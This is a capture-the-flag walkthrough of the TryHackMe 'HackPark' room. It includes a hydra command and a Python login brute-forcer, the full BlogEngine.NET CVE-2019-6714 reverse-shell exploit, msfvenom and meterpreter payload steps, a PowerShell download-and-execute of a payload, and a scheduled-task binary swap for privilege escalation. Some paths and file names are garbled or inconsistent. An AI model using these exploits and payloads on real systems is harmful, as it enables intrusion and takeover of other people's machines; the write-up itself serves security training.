+++
title = "hackpark - Web-pentesting - tryhackme"
date = "2026-12-09"
author = "Silent Resistor"
+++

## 1. Brute force using the hydra - Vulnerable windows machine
- We need to find a login page to attack and identify what type of request the form is making to the webserver. Typically, web servers make two types of requests, a GET request which is used to request data from a webserver and a POST request which is used to send data to a server.

- You can check what request a form is making by right clicking on the login form, inspecting the element and then reading the value in the method field. You can also identify this if you are intercepting the traffic through BurpSuite (other HTTP methods can be found here).

- What request type is the Windows website login form using? POST.
```bash
# brute force using the hydra
# Assuming admin as the user
# get the post url and payload data by intercepting the login request in the burp.
# Replace the Username and password value fields with the hydra placeholders `^USER^` and `^PASS^`.
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.48.146.71 http-post-form "/Account/login.aspx:__VIEWSTATE=eJ7u5Ozk8o3AMqVKNqd4jLFLN6ivSpOjPbzNVAYmCcnk9MrbyEyTR36zdP82FvCGun8yUBpWDUvX%2BP9pIfwLiV3Zwl4ZZ0Z%2BkszaNJaS9zirVtOo4mHtNsV%2BOeOa9eI%2FazPl1mWJ3akRwsnAmi9moty2hLE5u5cNfrFN%2FAI71V2hdON2DNEb8dLWcbAQDRWe9sTeBnpZ0YhEgWwHymDj%2FJYOO6hRl7t3lqwnotYu9LLTuK7%2FkuuiTcwBS4qUsp37t38McyBooZU6%2FBZvLG%2FvSHc7QOjIDVj72m8kWYv7k%2F33zsXFQxaMi6Zv2Le5J0jPkXE72fs%2Fv1Cqt%2BdoSKaSI5SDWSztZ%2FBOwRZfsVaD6PPrpt5L&__EVENTVALIDATION=NNs9uF9xHCBdP52sc1fudonlY0aVgYuIx%2BIIztcvOo0GA8SzaN2eqte%2B81fa%2FIHf8UrIc7Y2DjIuji8lZeucB4ATbvw5VcAmmaTJI%2F2uUrWFkfm1Rw%2Brgh4TG1QmjbnlyzlID8ZSq0OmNScxKTIWayri2%2FdPWUvHX2X%2Fm5WylmjqgAxq&ctl00%24MainContent%24LoginUser%24UserName=^USER^&ctl00%24MainContent%24LoginUser%24Password=^PASS^&ctl00%24MainContent%24LoginUser%24RememberMe=on&ctl00%24MainContent%24LoginUser%24LoginButton=Log+in:Login failed" -I -t 64 -V
```

- Alternatively i have tried with python before, because of specific reason.
- __VIEWSITE and __EVENTVALIDATION fields are being changed by the server for every request, and i thought bruteforcing password with the same _VIEWSITE and _EVENTVALDATION values might cause the failure.
- So, i have written a python script that brute force password by fetching new _VIEWSITE and __EVENVALIDATION values for every reqest.
```python
import asyncio
import httpx
from bs4 import BeautifulSoup

# do not ever urlencode the strings if we use the request.post(url, data=data), it will take care of encoding on its own.
# so, replace %24 --> $,  + --> space etc.
url = "http://10.49.175.130/Account/login.aspx"
USERNAME = "ctl00$MainContent$LoginUser$UserName"
PASSWORD = "ctl00$MainContent$LoginUser$Password"
REMEMBE_RME = "ctl00$MainContent$LoginUser$RememberMe"
LOGIN_BUTTON = "ctl00$MainContent$LoginUser$LoginButton"
login_button = "Log in"
username = "admin"
password_file_path = "/usr/share/wordlists/rockyou.txt"

with open(password_file_path, "r", encoding="utf-8", errors="ignore") as f:
    passwords = [line.strip() for line in f if line.strip()]

# passwords = passwords[:500000]
async def send_post(client, semaphore, url, password):
    #lock, ensure only N requests run simultaneosly
    async with semaphore:
        try:
            response_1 = await client.get(url)
            soup = BeautifulSoup(response_1.text, "html.parser")
            viewstate = soup.find(
                "input", {"name": "__VIEWSTATE"}
            )["value"]

            eventvalidation = soup.find(
                "input", {"name": "__EVENTVALIDATION"}
            )["value"]

            data = {"__VIEWSTATE": viewstate, "__EVENTVALIDATION": eventvalidation, USERNAME: username, PASSWORD: password, LOGIN_BUTTON: login_button}
            response = await client.post(url, data=data)
            return data, response

        except httpx.HTTPError as e:
            print(f"error: {e}")
            return password, None


async def main():        
    semaphore = asyncio.Semaphore(64)
    
    # reuse the single client with a reasonable timout
    async with httpx.AsyncClient() as client:
        tasks = [
            asyncio.create_task(send_post(client, semaphore, url, password))
            for password in  passwords
        ]
        
        # check reponses as soon as each one arrives
        for completed_task in asyncio.as_completed(tasks):
            data, response = await completed_task
            if "Login failed" not in response.text and "error has occurred" not in response.text:
                print(f" [+] Found valid password, creds: {username}:{data.get(PASSWORD)}")
                break
            else:
                print(f" [-] Attempted: {data.get(PASSWORD)}")
                if data.get(PASSWORD) == "1qaz2wsx":
                    import pdb; pdb.set_trace()
   
        for task in tasks:
            if not task.done():
                task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)

asyncio.run(main())
```

## 2. Comprise the machine

- In this task, we will identify and execute a public exploit (from exploit-db.com) to get initial access on this Windows machine!

- Exploit-Database is a CVE (common vulnerability and exposures) archive of public exploits and corresponding vulnerable software, developed for the use of penetration testers and vulnerability researches. It is owned by Offensive Security (who are responsible for OSCP and Kali).

- Identified the BlogEngine Version as 3.3.6.0 
- Which has the Vulnerability: `CVE-2019-6714 - BlogEngine.NET <= 3.3.6 Directory Traversal RCE` Identifie d by running `searchsploit BlogEngine 3.3.6.0`.
- Please look here at [ExploitDB](https://www.exploit-db.com/exploits/46353) for referece.

- Path traversal vulnerability leading to remote code execution.  This vulnerability affects BlogEngine.NET versions 3.3.6 and below.  This is caused by an unchecked "theme" parameter that is used to override the default theme for rendering blog pages.  The vulnerable code can be seen in this file:` /Custom/Controls/PostList.ascx.cs` at  `https://github.com/rxtur/BlogEngine.NET/`


- **Attack**
    - First we set the TcpClient addres and port with in method below to our attack host, who has a reverse tcp listener waiting for a connection.
    - Next, we upload this file through file manager. 
    - In the current (3.3.6) version of BlogEngine, this is done by eiditing a post and clicking on icon that looks like an `open flie` in the toolbar. 
    - Note that this file must be uploaded as PostView.ascx, once uploaded, the file will be in the `/App_Data/file` directory off of the document post. The admin page that allows upload is `http://10.49.175.130/admin/app/editor/editpost.cshtml?id=<post-id>`.
    - finally, the vulnerability is triggered by accessing the baseURL for the blog with a theme override specified like so: `http://10.49.175.130/?theme=../../App_Data/files`
```cs
# Exploit Title: BlogEngine.NET <= 3.3.6 Directory Traversal RCE
# Date: 02-11-2019
# Exploit Author: Dustin Cobb
# Vendor Homepage: https://github.com/rxtur/BlogEngine.NET/
# Software Link: https://github.com/rxtur/BlogEngine.NET/releases/download/v3.3.6.0/3360.zip
# Version: <= 3.3.6
# Tested on: Windows 2016 Standard / IIS 10.0
# CVE : CVE-2019-6714

<%@ Control Language="C#" AutoEventWireup="true" EnableViewState="false" Inherits="BlogEngine.Core.Web.Controls.PostViewBase" %>
<%@ Import Namespace="BlogEngine.Core" %>

<script runat="server">
	static System.IO.StreamWriter streamWriter;

    protected override void OnLoad(EventArgs e) {
        base.OnLoad(e);

	using(System.Net.Sockets.TcpClient client = new System.Net.Sockets.TcpClient("10.49.175.130", 4445)) {
		using(System.IO.Stream stream = client.GetStream()) {
			using(System.IO.StreamReader rdr = new System.IO.StreamReader(stream)) {
				streamWriter = new System.IO.StreamWriter(stream);
						
				StringBuilder strInput = new StringBuilder();

				System.Diagnostics.Process p = new System.Diagnostics.Process();
				p.StartInfo.FileName = "cmd.exe";
				p.StartInfo.CreateNoWindow = true;
				p.StartInfo.UseShellExecute = false;
				p.StartInfo.RedirectStandardOutput = true;
				p.StartInfo.RedirectStandardInput = true;
				p.StartInfo.RedirectStandardError = true;
				p.OutputDataReceived += new System.Diagnostics.DataReceivedEventHandler(CmdOutputDataHandler);
				p.Start();
				p.BeginOutputReadLine();

				while(true) {
					strInput.Append(rdr.ReadLine());
					p.StandardInput.WriteLine(strInput);
					strInput.Remove(0, strInput.Length);
				}
			}
		}
    	}
    }

    private static void CmdOutputDataHandler(object sendingProcess, System.Diagnostics.DataReceivedEventArgs outLine) {
   	StringBuilder strOutput = new StringBuilder();

       	if (!String.IsNullOrEmpty(outLine.Data)) {
       		try {
                	strOutput.Append(outLine.Data);
                    	streamWriter.WriteLine(strOutput);
                    	streamWriter.Flush();
                } catch (Exception err) { }
        }
    }

</script>
<asp:PlaceHolder ID="phContent" runat="server" EnableViewState="false"></asp:PlaceHolder>
```


- Our netcat session is a little unstable, so lets generate another reverse shell using msfvenom. If you don't know how to do this, I suggest checking out the Metasploit module!
```bash
# generate the payload, and start the http server, and listner
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.137.71 LPORT=8080 -a x86 --encoder x86/shikata_ga_nai -f exe -o shell.exe
python3 -m http.server 
msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.137.71; set LPORT 8080; exploit"

# on winodws machine
cd C:\Users\Public\Desktop
powershell -Command "(New-Object System.Net.WebClient).DownloadFile('http://192.168.137.71:8000/shell.exe', 'shell.exe')"
.\shell.exe
# hope you get the meterpreter shell.

Meterpreter> sysinfo
# Computer        : HACKPARK
# OS              : Windows Server 2012 R2 (6.3 Build 9600).
# Architecture    : x64
# System Language : en_US
# Domain          : WORKGROUP
# Logged On Users : 1
# Meterpreter     : x86/windows
```

- Can you spot a service running some automated task that could be easily exploited? What is the name of this service?
```powershell
# most of the time, Automation is done by the Schedular service, check after it.
wmic service list brief 
# WindowsScheduler

# Lets understand, and search for the files related to the shedular
cd C:\Prgrams Files (x86)/SystemSchedular/
dir /A
# you may find these directory is writable, and has many binaries.
# if we go little deeper,
cd Events/
# you may see the log file that indicate a Administrative task has been triggered for every 1 mins, and stopped.
# that task binary is Message.exe.
# If we replace theis Message.exe with our shell payload, Administrative task will execute it, and get us with the reverse shell.


# on attacker machine.
# lets generate the payload again in attacker machine, start and listner
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.137.71 LPORT=8081 -a x86 --encoder x86/shikata_ga_nai -f exe -o shell2.exe
msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST 192.168.137.71; set LPORT 8081; exploit"

# Use the Meterpreter shell to upload the shell2.exe
Meterpreter> upload shell2.exe
Meterpreter> shell
move C:\Prgrams Files (x86)/SystemSchedular/Message.exe C:\Prgrams Files (x86)/SystemSchedular/Message.bak
move shell.exe C:\Prgrams Files (x86)/SystemSchedular/Message.exe

# once the Task started running, we will get the shell with Administrator privs.
# get the Jeff's and ADministrator Flags
type C:\Users\Jeffs\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt
```

## 3. Privilage Esacaltion without Metasploit
- Now you know how to pull files from your machine to the victims machine, we can pull winPEAS.bat to the system using the same method!

- WinPeas is a great tool which will enumerate the system and attempt to recommend potential vulnerabilities that we can exploit. The part we are most interested in for this room is the running processes!

```bash
# attacker machine
curl -fsSL https://raw.githubusercontent.com/peass-ng/PEASS-ng/refs/heads/master/winPEAS/winPEASps1/winPEAS.ps1 -o winPEAS.ps1
# using metarpreter, upload it to the winodws
Meterpreter> upload winPEAS.ps1
Meterpreter> shell

.\winPEAS.ps1
```














